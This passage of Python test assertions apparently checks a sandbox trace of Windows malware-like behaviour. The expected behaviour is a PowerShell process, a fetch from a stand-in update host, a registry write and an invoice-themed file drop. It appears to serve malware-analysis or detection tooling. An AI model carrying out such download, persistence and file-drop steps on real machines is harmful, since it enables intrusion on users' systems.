    assert r["result"]["tool"] == "winmock" and not t["errors"], t["errors"]
    assert any(p["command_line"].startswith("powershell -NoProfile") for p in t["processes"])
    assert any(n["url"] == "http://cdn-update.example.net/lote/2026-0187" for n in t["network"])
    assert any(x["op"] == "reg_write_value" and x["path"].endswith("Facturas") for x in t["registry"])
    assert any(f["path"].endswith(r"Facturas\factura.txt") for f in t["files"])
